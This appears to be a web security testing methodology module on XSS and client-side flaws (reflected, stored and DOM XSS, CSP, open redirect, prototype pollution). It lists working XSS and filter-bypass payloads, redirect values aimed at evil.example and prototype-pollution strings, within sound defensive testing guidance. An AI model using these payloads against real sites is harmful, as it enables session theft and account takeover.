# Module — XSS and client-side

**Trigger:** anything the app later renders. Concretely: profile and display names, comments and reviews, support tickets and their admin view, file names shown in a listing, chat messages, markdown and rich text, notification bodies, email templates, error messages that echo input, redirect parameters, `postMessage` listeners, `document.write`, `innerHTML`, framework escape hatches, localStorage/sessionStorage use, and any `#hash` read by the SPA.

---

## H-01 Reflected XSS

| | |
|---|---|
| CWE | CWE-79 Improper Neutralization of Input During Web Page Generation ("Cross-site Scripting") |
| WSTG | WSTG-INPV-01 |
| ASVS | V5.3.3 |
| CAPEC | CAPEC-63 |

Procedure:

1. Send a unique marker `zqx123` in every parameter — query, path, body, headers that get echoed (`Referer`, `User-Agent` on error pages).
2. Search the raw response for the marker.
3. For each hit, look at the **exact context**:

| Context | Breakout |
|---|---|
| HTML text | `<zqx>`, then `<img src=x onerror=alert(1)>` |
| Attribute, double quoted | `"` then `" onmouseover="alert(1)` |
| Attribute, unquoted | ` x onmouseover=alert(1)` |
| `<script>` block | `';alert(1)//`, `</script><script>alert(1)</script>` |
| URL / `href` | `javascript:alert(1)`, `data:text/html,...` |
| CSS | `</style><img src=x onerror=alert(1)>` |

**Trap — this is where most reports die:** the marker appearing in the response is **not** XSS. Check that (a) it is not already HTML-encoded, (b) it lands in a *parsed* context, (c) no CSP blocks execution, and (d) the browser actually executes it. A payload inside `<textarea>`, inside a JS string that is escaped, or between `<!-- -->` is not executable.

Use `alert(document.domain)` or a `fetch` to a benign path as the proof, and confirm in a real browser session (the in-app browser is fine).

## H-02 Stored XSS

| | |
|---|---|
| CWE | CWE-79 · CWE-116 Improper Encoding or Escaping of Output |
| WSTG | WSTG-INPV-02 |
| ASVS | V5.3.3 |

Same procedure, but the payload is stored via one endpoint and rendered via another. Priority targets: anything an **admin or support agent** views — that is where stored XSS becomes Critical (session theft, or an action taken as the admin).

Deliver the payload from your own account, and observe the render in your own second session. Do not deliver to a real user.

Record: input endpoint, storage, render endpoint, render context for each consumer (web, email, mobile, PDF export, admin backend). A payload safe on the web but live in the admin panel is the finding.

## H-03 DOM XSS

| | |
|---|---|
| CWE | CWE-79 · CWE-83 Improper Neutralization in Attributes · CWE-1321 |
| WSTG | WSTG-CLNT-01 |

You cannot see DOM XSS from a raw HTTP response. Do this in the browser:

1. In the page's JS, search for `innerHTML`, `outerHTML`, `document.write`, `eval`, `insertAdjacentHTML`, `location`, `location.hash`, `location.search`, `document.URL`, `window.name`, `postMessage`, and every framework's raw-HTML escape hatch (`dangerouslySetInnerHTML`, `v-html`, `[innerHTML]`, `{@html`).
2. Trace: does the source reach the sink through a sanitiser? Read the sanitiser.
3. Test with the hash/fragment and the query string, since fragments are never sent to the server and therefore never server-sanitised.

## H-04 Payloads that bypass common filters

| | |
|---|---|
| CWE | CWE-79 · CWE-20 |
| WSTG | WSTG-INPV-01 |

Try, in this order, only after basic tags are confirmed filtered:

- `<img src=x onerror=alert(1)>`, `<svg/onload=alert(1)>`, `<body onload=alert(1)>`
- `<img src=x:alert(alt) onerror=eval(src)>`
- `<scr<script>ipt>alert(1)</scr</script>ipt>`
- `<<script>script>alert(1)<</script>/script>`
- `<a href="javascript&colon;alert(1)">`, `&#106;avascript:`
- `<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>`
- Event handlers on allowed tags: `<b onmouseover=...>`, `<details open ontoggle=...>`
- `<iframe srcdoc="...">`
- In an attribute: `" autofocus onfocus=alert(1) x="`

**Do not** write an automated HTML sanitiser bypass suite. Pick the one payload that fits the observed filter, and move on.

## H-05 CSP and clickjacking reality check

| | |
|---|---|
| CWE | CWE-1021 Improper Restriction of Rendered UI Layers · CWE-693 |
| WSTG | WSTG-CLNT-09 |

- Read the CSP. `unsafe-inline`, `unsafe-eval`, a wildcard, a bypassable `script-src` with a JSONP endpoint or an open redirect on an allowlisted host, or `object-src` missing — say which, and whether an XSS you already found would be blocked.
- Clickjacking: a missing `X-Frame-Options`/`frame-ancestors` is **Informational** unless you show a state-changing action a user can be tricked into (an in-scope action, with a PoC page you control).

## H-06 Open redirect and other DOM sinks

| | |
|---|---|
| CWE | CWE-601 URL Redirection to Untrusted Site · CWE-1021 · CWE-838 |
| WSTG | WSTG-CLNT-04 |

Values to try in `next`, `return`, `redirect`, `callback`, `url`, `continue`, `dest`: `//evil.example`, `https://evil.example`, `/\evil.example`, `https:evil.example`, `//evil.example/%2e%2e`, `/\/evil.example`, `https://target.example@evil.example`.

**Validation:** the `Location` header or the DOM navigation must actually point at your domain. A redirect to another path on the same host is not this.

Open redirect alone is usually Low; it becomes High when it feeds an OAuth `redirect_uri` check or a password-reset link — cross-reference `oauth-jwt.md`.

## H-07 Prototype pollution in the client

| | |
|---|---|
| CWE | CWE-1321 Improperly Controlled Modification of Object Prototype Attributes |
| WSTG | WSTG-CLNT-02 (adjacent) |

`?__proto__[marker]=1`, `?constructor[prototype][marker]=1`. Then check in the console whether `({}).marker` is defined, or whether some behaviour changed. Library-specific gadget chains (jQuery, lodash) are a lead, not a finding, unless you show a concrete effect.

---

## Validation criteria

| Claim | Evidence required |
|---|---|
| Reflected XSS | Payload executes in a real browser, screenshot of the dialog or a request to your benign path, and the raw request |
| Stored XSS | The payload persists across sessions and executes for a *different* viewer |
| DOM XSS | The source-to-sink path, and the fragment/query that triggers it |
| Filter bypass | The exact filter behaviour and why the payload passes |
| Not a finding | Marker reflected but encoded, or in a non-executable context, or blocked by CSP you have read |

A "self-XSS" that requires the victim to paste code into their console is **not** a finding. A UI-only reflection inside a JSON response that is never rendered as HTML is **not** a finding.
